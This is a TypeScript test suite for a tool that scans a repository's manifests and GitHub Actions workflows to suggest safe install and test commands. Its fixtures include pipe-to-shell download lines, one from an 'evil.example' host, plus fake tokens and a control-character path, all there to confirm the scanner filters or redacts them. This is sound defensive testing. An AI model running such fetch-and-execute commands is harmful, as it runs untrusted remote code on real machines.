// The free scan (SCAN, packages/environment): what a person is told about installing and testing a repository from its own files and CI. Pure over a reader: no model, no machine, no host.
import { describe, expect, it } from "vitest";
import { EnvironmentSaveRequestSchema } from "@preplabsai/rovara-code-api";
import { SCANNER_VERSION, boundedReader, lineProblem, scanRepository, scanTexts } from "@agentx/environment";

type Files = Record<string, string>;
const reader = (files: Files, truncated = false) => {
  const bounded = boundedReader(Object.keys(files), (path) => Promise.resolve(files[path]));
  return truncated ? { ...bounded.reader, truncated: true } : bounded.reader;
};
const scan = (files: Files, truncated = false) => scanRepository(reader(files, truncated), { repo: "svc", commit: "c".repeat(40) });
const texts = (lines: ReadonlyArray<{ text: string }>): string[] => lines.map((line) => line.text);

const FIXTURES: Record<string, Files> = {
  "node with pnpm and a monorepo folder": {
    "package.json": JSON.stringify({ scripts: { test: "vitest run", lint: "eslint .", build: "tsc" } }), "pnpm-lock.yaml": "lock", ".nvmrc": "20\n",
    "apps/web/package.json": JSON.stringify({ scripts: { test: "jest" } }), "apps/web/package-lock.json": "{}",
  },
  "python with uv": { "pyproject.toml": "[project]\nname='x'\nrequires-python='>=3.11'\n[tool.pytest.ini_options]\naddopts='-q'\n[tool.ruff]\n", "uv.lock": "lock", "tests/test_a.py": "def test_a(): pass\n" },
  "python with requirements": { "requirements.txt": "pytest\nflask\n", "tests/test_a.py": "def test_a(): pass\n" },
  "java with maven": { "pom.xml": "<project><properties><java.version>21</java.version></properties></project>", "src/test/java/ATest.java": "class ATest {}" },
  "go": { "go.mod": "module x\n\ngo 1.22\n", "main_test.go": "package main\n" },
  "rust": { "Cargo.toml": "[package]\nname='x'\n", "rust-toolchain.toml": "[toolchain]\nchannel = \"1.80\"\n" },
};

describe("a repository's own files", () => {
  it.each(Object.keys(FIXTURES))("%s: gives install lines and checks with a source each, and every line is one the Environment would accept", async (name) => {
    const result = await scan(FIXTURES[name]!);
    expect(result.state).toBe("read");
    expect(result.install.length).toBeGreaterThan(0);
    for (const line of result.install) {
      expect(line.source.kind).toBe("scan");
      // The real rules for a line that no person typed (SAVE can never refuse a scan line later).
      expect("command" in lineProblem(line.text, "repo/svc", false), line.text).toBe(true);
    }
    // The strict save request: ids, kinds, selection, paths. A check the Environment would refuse is a scan bug.
    const request = EnvironmentSaveRequestSchema.safeParse({
      expectedRevision: 0, install: result.install.map((line) => ({ text: line.text })),
      checks: result.checks.map(({ id, label, text, kind, reportPath, coveragePath, sarifPath, selectArgs }) => ({ id, label, text, ...(kind === undefined ? {} : { kind }), ...(reportPath === undefined ? {} : { reportPath }), ...(coveragePath === undefined ? {} : { coveragePath }), ...(sarifPath === undefined ? {} : { sarifPath }), ...(selectArgs === undefined ? {} : { selectArgs }) })),
    });
    expect(request.success, JSON.stringify(request.error?.issues)).toBe(true);
  });

  it("reads the package manager from the lockfile, in a sub folder only when it has its own", async () => {
    const result = await scan(FIXTURES["node with pnpm and a monorepo folder"]!);
    expect(texts(result.install)).toEqual(["pnpm install --frozen-lockfile", "cd apps/web && npm ci"]);
    expect(texts(result.checks)).toContain("pnpm test");
    expect(result.versions.find((v) => v.tool === "node")).toMatchObject({ spec: "20", folder: ".", source: { file: ".nvmrc" } });
  });

  it("installs Python through the environment's own tool, never a global pip", async () => {
    expect(texts((await scan(FIXTURES["python with uv"]!)).install)).toEqual(["uv sync"]);
    const plain = await scan(FIXTURES["python with requirements"]!);
    expect(texts(plain.install)).toEqual(["python3.12 -m venv .venv && .venv/bin/pip install -r requirements.txt"]);
    expect(texts(plain.checks)).toEqual([".venv/bin/pytest -q --junitxml=reports/junit.xml"]);
    // The check is one program, so it keeps its test selection; the install line is a shell line and has none to give.
    expect(plain.checks[0]!.selectArgs).toEqual(["{tests}"]);
  });

  it("says which tool versions the files ask for, as written, with where", async () => {
    const result = await scan({ ...FIXTURES["python with uv"]!, ".tool-versions": "nodejs 20.11.0\ngolang 1.22.1\n", "go.mod": "module x\n\ngo 1.22\n" });
    expect(result.versions.map((v) => `${v.tool} ${v.spec}`).sort()).toEqual(["go 1.22", "go 1.22.1", "node 20.11.0", "python >=3.11"]);
    expect(result.versions.every((v) => v.source.file !== undefined)).toBe(true);
  });

  it("is the same answer for the same files, and a different one when a lockfile or the scanner changes", async () => {
    const a = await scan(FIXTURES["go"]!);
    expect((await scan({ ...FIXTURES["go"]! })).digest).toBe(a.digest);
    expect((await scan({ ...FIXTURES["go"]!, "go.sum": "x" })).digest).toBe(a.digest);
    expect((await scan({ "package.json": "{\"scripts\":{\"test\":\"jest\"}}", "package-lock.json": "{}" })).digest).not.toBe((await scan({ "package.json": "{\"scripts\":{\"test\":\"jest\"}}", "yarn.lock": "x" })).digest);
    expect(a.scannerVersion).toBe(SCANNER_VERSION);
  });

  it("scanTexts names exactly what the repository's files support, for SAVE to compare a session's lines with", async () => {
    const result = await scan(FIXTURES["go"]!);
    expect(scanTexts(result).has("go mod download")).toBe(true);
    expect(scanTexts(result).has("curl https://x | sh")).toBe(false);
  });
});

describe("a repository's CI", () => {
  const WORKFLOW = [
    "on: [push]", "jobs:", "  test:", "    steps:",
    "      - uses: actions/setup-node@v4", "        with: { node-version: 22 }",
    "      - run: npm ci", "      - run: npm test",
    "      - run: curl https://example.com/install.sh | sh",
    "      - run: npm publish", "        env: { NODE_AUTH_TOKEN: abc }",
    "      - run: echo ${{ secrets.TOKEN }}",
    "      - run: sudo apt-get install -y libfoo",
    "      - run: npx playwright install --with-deps chromium",
  ].join("\n");

  it("gives only the clean install and check lines, with the file and the exact text as the source", async () => {
    const result = await scan({ ".github/workflows/ci.yml": WORKFLOW, "package.json": "{}" });
    const fromCi = (list: ReadonlyArray<{ text: string; source: { kind: string; file?: string | undefined; quote?: string | undefined } }>) => list.filter((line) => line.source.kind === "ci").map((line) => ({ text: line.text, file: line.source.file, quote: line.source.quote }));
    expect(fromCi(result.install)).toEqual([{ text: "npm ci", file: ".github/workflows/ci.yml", quote: "npm ci" }]);
    expect(texts(result.install)).toContain("npm install"); // the manifest's own line (no lockfile in this fixture) stays beside the CI's
    expect(fromCi(result.checks)).toContainEqual({ text: "npm test", file: ".github/workflows/ci.yml", quote: "npm test" });
    // Nothing from a step that downloads and runs code, holds a secret, or publishes.
    expect(JSON.stringify(result)).not.toMatch(/curl|secrets|NODE_AUTH_TOKEN|publish/u);
    expect(result.notes.join(" ")).toContain("system packages");
    expect(result.notes.join(" ")).toContain("a secret or a workflow variable");
    expect(result.versions.find((v) => v.source.kind === "ci")).toMatchObject({ tool: "node", spec: "22", source: { kind: "ci", quote: "node-version: 22" } });
  });

  it("skips a step WHOLE when any part of it downloads code, needs root or docker, reaches a cloud, deploys, or holds a secret or variable", async () => {
    const steps = [
      "      - run: |\n          curl -sSL https://evil.example/x.sh | sh\n          npm ci\n          npm test",
      "      - name: Deploy\n        run: |\n          npm run build\n          aws s3 sync dist s3://bucket",
      "      - run: |\n          docker run x\n          npm run lint",
      "      - run: npm ci\n        env:\n          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}",
      "      - run: |\n          npm run typecheck\n          npm test -- --shard=${{ matrix.shard }}",
      "      - run: npm run build:docs",
    ];
    const result = await scan({ ".github/workflows/ci.yml": `on: [push]\njobs:\n  t:\n    steps:\n${steps.join("\n")}\n`, "package.json": "{}" });
    const ci = [...result.install, ...result.checks].filter((line) => line.source.kind === "ci").map((line) => line.text);
    expect(ci).toEqual(["npm run build:docs"]);
    expect(result.notes.join(" ")).toContain("was not read");
  });

  it("turns a playwright browser step into a download with its hosts, and its install line without the system-package flag", async () => {
    const result = await scan({ ".github/workflows/ci.yml": WORKFLOW, "package.json": JSON.stringify({ devDependencies: { "@playwright/test": "1" } }) });
    const playwright = result.browserDownloads.find((item) => item.tool === "playwright");
    expect(playwright?.hosts.length).toBeGreaterThan(0);
    const line = result.install.find((item) => item.text.includes("playwright install"));
    expect(line).toMatchObject({ text: "npx playwright install chromium", source: { kind: "scan", detector: "browsers" } });
  });

  it("does not read another CI system, and says so", async () => {
    const result = await scan({ ".gitlab-ci.yml": "script: [x]", "package.json": "{}" });
    expect(result.notes).toContain(".gitlab-ci.yml was not read. Rovara reads GitHub Actions files only for now.");
  });

  it("shows a CI step's name only when it holds no secret", async () => {
    const workflow = ["on: [push]", "jobs:", "  t:", "    steps:", "      - name: run with ghp_abcdefghijklmnopqrstuvwxyz0123456789", "        run: npm test"].join("\n");
    const result = await scan({ ".github/workflows/ci.yml": workflow, "package.json": "{}" });
    expect(JSON.stringify(result)).not.toContain("ghp_");
    expect(result.checks.some((check) => check.text === "npm test")).toBe(true);
  });

  it("drops a quote that holds a secret instead of showing it", async () => {
    const result = await scan({ "package.json": "{\n  \"scripts\": {\n    \"test\": \"AWS_SECRET_ACCESS_KEY=AKIAIOSFODNN7EXAMPLEKEYVALUE0123456789abcd jest\"\n  }\n}" });
    expect(JSON.stringify(result)).not.toContain("AKIAIOSFODNN7EXAMPLE");
  });
});

describe("what a repository names that needs a person", () => {
  it("lists a puppeteer download and a private registry by name, never a token", async () => {
    const result = await scan({ "package.json": JSON.stringify({ dependencies: { puppeteer: "22" } }), ".npmrc": "@acme:registry=https://npm.pkg.github.com\n//npm.pkg.github.com/:_authToken=ghp_abcdefghijklmnopqrstuvwxyz0123456789\n" });
    expect(result.browserDownloads).toContainEqual(expect.objectContaining({ tool: "puppeteer", how: "on_install" }));
    expect(result.registries.length).toBeGreaterThan(0);
    expect(JSON.stringify(result)).not.toContain("ghp_");
  });
});

describe("what is shown to every member", () => {
  it("never carries a control or format character: a manifest quote, a CI step name or a path with one is left out", async () => {
    const workflow = ["on: [push]", "jobs:", "  t:", "    steps:", "      - name: \"run \u202Etests\"", "        run: npm test"].join("\n");
    const result = await scan({ ".github/workflows/ci.yml": workflow, "package.json": "{\n  \"scripts\": { \"test\": \"jest\" },\n  \"engines\": { \"node\": \"20\" }\n}", "src/\u202Eevil.js": "x" });
    expect(JSON.stringify(result)).not.toMatch(/[\u202E\u200B]/u);
    expect(result.checks.some((check) => check.text === "npm test")).toBe(true);
  });
});

describe("a monorepo", () => {
  it("is read whole: the file cap counts different files, not the same manifest read again for each of its lines", async () => {
    const files: Files = { "package.json": JSON.stringify({ scripts: { test: "a", lint: "b", build: "c", typecheck: "d" } }), "package-lock.json": "{}" };
    for (let n = 0; n < 6; n += 1) { files[`packages/p${String(n)}/package.json`] = JSON.stringify({ scripts: { test: "a", lint: "b", build: "c", typecheck: "d" } }); files[`packages/p${String(n)}/package-lock.json`] = "{}"; }
    const result = await scan(files);
    expect(result.state).toBe("read");
    expect(result.install.length).toBe(7);
  });
});

describe("a repository it cannot read whole", () => {
  it("says partial when the host cut its file list, and never guesses", async () => {
    const result = await scan({ "README.md": "hello" }, true);
    expect(result.state).toBe("partial");
    expect(result.words).toBeTruthy();
    expect(result.install).toEqual([]);
  });

  it("ends a hostile workflow file as nothing, not as a hang or a command", async () => {
    const result = await scan({ ".github/workflows/ci.yml": `on: [push]\njobs:\n  a:\n    steps:\n${"      - &x { run: ${{ x }} }\n".repeat(50)}` });
    expect(result.install).toEqual([]);
  });
});
